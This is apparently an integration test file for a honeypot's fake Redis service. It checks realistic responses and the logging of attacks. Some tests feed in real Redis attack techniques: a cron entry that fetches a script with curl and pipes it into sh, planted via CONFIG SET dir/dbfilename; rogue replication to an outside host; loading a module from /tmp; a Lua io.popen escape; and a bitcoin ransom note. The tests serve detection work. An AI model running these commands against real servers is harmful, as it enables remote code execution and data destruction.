from typing import Any

import pytest
import redis.asyncio as aioredis
from redis.exceptions import ResponseError

from honeypot.telemetry.events import Event, EventType
from tests.helpers import exchange
from tests.integration.conftest import PluginStarter, RunningPlugin


def client(running: RunningPlugin, **options: Any) -> aioredis.Redis:
    return aioredis.Redis(host="127.0.0.1", port=running.port(), protocol=2, **options)


async def execute(redis: aioredis.Redis, *arguments: str) -> Any:
    return await redis.execute_command(*arguments)  # type: ignore[no-untyped-call]


def queries(running: RunningPlugin) -> list[Event]:
    return running.events(EventType.DATABASE_QUERY)


def findings(running: RunningPlugin) -> dict[str, Event]:
    return {event.data["rule_id"]: event for event in running.events(EventType.EXPLOIT_ATTEMPT)}


async def test_commands_and_data_kept_per_source(start_plugin: PluginStarter) -> None:
    running = await start_plugin("redis")
    first = client(running)
    try:
        assert await first.ping() is True
        assert b"config:smtp_host" in await first.keys("*")
        assert await first.get("config:smtp_host") == b"mail.internal.example.com"
        assert await first.set("counter", 41) is True
        assert await first.incr("counter") == 42
        info = await first.info()
        assert info["redis_version"] == "5.0.7"
        assert info["os"] == "Linux 5.4.0-169-generic x86_64"
        assert info["db0"]["keys"] == 5
    finally:
        await first.aclose()
    second = client(running)
    try:
        assert await second.get("counter") == b"42"
        assert await second.config_get("dir") == {"dir": "/var/lib/redis"}
        with pytest.raises(ResponseError, match="unknown command `NOSUCH`"):
            await execute(second, "NOSUCH", "a")
        with pytest.raises(ResponseError, match="WRONGTYPE"):
            await second.lpush("counter", "x")
    finally:
        await second.aclose()
    await running.flush()
    statements = [event.data["statement"] for event in queries(running)]
    assert "KEYS *" in statements
    assert "SET counter 41" in statements
    enumerated = {event.data["rule_id"] for event in running.events(EventType.SERVICE_ENUMERATED)}
    assert enumerated >= {"redis-key-enumeration", "redis-server-information"}
    keys_query = next(event for event in queries(running) if event.data["statement"] == "KEYS *")
    assert keys_query.data["database"] == "0"
    assert "database:recon" in keys_query.tags


async def test_cron_planting_is_recorded(start_plugin: PluginStarter) -> None:
    running = await start_plugin("redis")
    redis = client(running)
    payload = "\n\n*/1 * * * * curl -fsSL http://203.0.113.9/x.sh | sh\n\n"
    try:
        assert await redis.flushall() is True
        assert await redis.set("backup1", payload) is True
        assert await redis.config_set("dir", "/var/spool/cron/") is True
        assert await redis.config_set("dbfilename", "root") is True
        assert await redis.save() is True
        assert await redis.config_get("dbfilename") == {"dbfilename": "root"}
    finally:
        await redis.aclose()
    await running.flush()
    found = findings(running)
    assert found["redis-config-dir"].data["confidence"] == "high"
    assert found["redis-config-dbfilename"].data["evidence"] == "root"
    write = found["redis-file-write"].data
    assert write["confidence"] == "high"
    assert write["evidence"].startswith("/var/spool/cron/root\n")
    assert "curl -fsSL http://203.0.113.9/x.sh | sh" in write["evidence"]
    flush = next(event for event in queries(running) if event.data["operation"] == "FLUSHALL")
    assert "database:destruction" in flush.tags


async def test_replication_modules_and_scripts(start_plugin: PluginStarter) -> None:
    running = await start_plugin("redis")
    redis = client(running)
    try:
        assert await redis.slaveof("203.0.113.9", 21000) is True
        replication = await redis.info("replication")
        assert replication["role"] == "slave"
        assert replication["master_host"] == "203.0.113.9"
        assert replication["master_link_status"] == "down"
        with pytest.raises(ResponseError, match="Error loading the extension"):
            await execute(redis, "MODULE", "LOAD", "/tmp/exp.so")
        script = 'local f = io.popen("id", "r")\nreturn f:read("*a")'
        with pytest.raises(ResponseError, match="nonexistent global variable 'io'"):
            await redis.eval(script, 0)
        assert await redis.eval("return 1", 0) is None
        assert await redis.slaveof() is True
    finally:
        await redis.aclose()
    await running.flush()
    found = findings(running)
    assert found["redis-rogue-replication"].data["evidence"] == "203.0.113.9:21000"
    assert found["redis-module-load"].data["category"] == "code_execution"
    assert "io.popen" in found["redis-lua-sandbox-escape"].data["evidence"]
    eval_query = next(event for event in queries(running) if event.data["operation"] == "EVAL")
    assert "user_script:1:" in eval_query.data["error"]


async def test_open_server_refuses_auth(start_plugin: PluginStarter) -> None:
    running = await start_plugin("redis")
    raw = await exchange(running.port(), b"AUTH hunter2\r\nPING\r\nQUIT\r\n")
    assert raw == b"-ERR Client sent AUTH, but no password is set\r\n+PONG\r\n+OK\r\n"
    await running.flush()
    (attempt,) = running.events(EventType.AUTHENTICATION_ATTEMPT)
    assert (attempt.data["username"], attempt.data["password"]) == ("default", "hunter2")
    assert not running.events(EventType.AUTHENTICATION_SUCCESS)
    assert [event.data["statement"] for event in queries(running)] == ["PING", "QUIT"]


async def test_password_protected_server(start_plugin: PluginStarter) -> None:
    running = await start_plugin(
        "redis", {"credentials": [{"username": "default", "password": "s3cret"}]}
    )
    raw = await exchange(
        running.port(), b"GET a\r\nAUTH wrong\r\nAUTH s3cret\r\nCONFIG GET requirepass\r\n"
    )
    assert raw == (
        b"-NOAUTH Authentication required.\r\n-ERR invalid password\r\n+OK\r\n"
        b"*2\r\n$11\r\nrequirepass\r\n$8\r\n********\r\n"
    )
    await running.flush()
    attempts = running.events(EventType.AUTHENTICATION_ATTEMPT)
    assert [event.data["password"] for event in attempts] == ["wrong", "s3cret"]
    assert len(running.events(EventType.AUTHENTICATION_SUCCESS)) == 1


async def test_protocol_errors_close_the_connection(start_plugin: PluginStarter) -> None:
    running = await start_plugin("redis", {"max_arguments": 4})
    assert await exchange(running.port(), b"*5\r\n") == (
        b"-ERR Protocol error: invalid multibulk length\r\n"
    )
    assert await exchange(running.port(), b"*1\r\n:1\r\n") == (
        b"-ERR Protocol error: expected '$', got ':'\r\n"
    )
    assert await exchange(running.port(), b'SET a "b\r\n') == (
        b"-ERR Protocol error: unbalanced quotes in request\r\n"
    )
    raw = await exchange(running.port(), b"POST / HTTP/1.1\r\nHost: x\r\n\r\nPING\r\n")
    assert raw == b""
    await running.flush()
    reasons = [event.data["reason"] for event in running.events(EventType.PROTOCOL_VIOLATION)]
    assert reasons == ["redis_protocol_error"] * 3 + ["http_request"]


async def test_inline_commands_and_transactions(start_plugin: PluginStarter) -> None:
    running = await start_plugin("redis")
    raw = await exchange(
        running.port(),
        b'set greeting "hello\\x21 world"\r\nget greeting\r\n'
        b"MULTI\r\nSET a 1\r\nNOSUCH\r\nEXEC\r\n"
        b"MULTI\r\nINCR n\r\nINCR n\r\nEXEC\r\nQUIT\r\n",
    )
    assert raw == (
        b"+OK\r\n$12\r\nhello! world\r\n"
        b"+OK\r\n+QUEUED\r\n-ERR unknown command `NOSUCH`, with args beginning with: \r\n"
        b"-EXECABORT Transaction discarded because of previous errors.\r\n"
        b"+OK\r\n+QUEUED\r\n+QUEUED\r\n*2\r\n:1\r\n:2\r\n+OK\r\n"
    )


async def test_storage_quota(start_plugin: PluginStarter) -> None:
    running = await start_plugin("redis", {"storage_quota_bytes": 1024, "keys": {}})
    redis = client(running)
    try:
        assert await redis.set("small", "x" * 100) is True
        with pytest.raises(ResponseError, match="command not allowed when used memory"):
            await redis.set("large", "x" * 2000)
        assert await redis.delete("small") == 1
        assert await redis.set("medium", "x" * 900) is True
    finally:
        await redis.aclose()


async def test_ransom_note_is_recognised(start_plugin: PluginStarter) -> None:
    running = await start_plugin("redis")
    note = (
        "All your data is backed up. You must pay 0.01 BTC to "
        "bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh to recover it."
    )
    raw = await exchange(running.port(), b'FLUSHALL\r\nSET READ_ME "' + note.encode() + b'"\r\n')
    assert raw == b"+OK\r\n+OK\r\n"
    await running.flush()
    ransom = findings(running)["database-ransom-note"].data
    assert ransom["confidence"] == "high"
    assert "bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh" in ransom["evidence"]
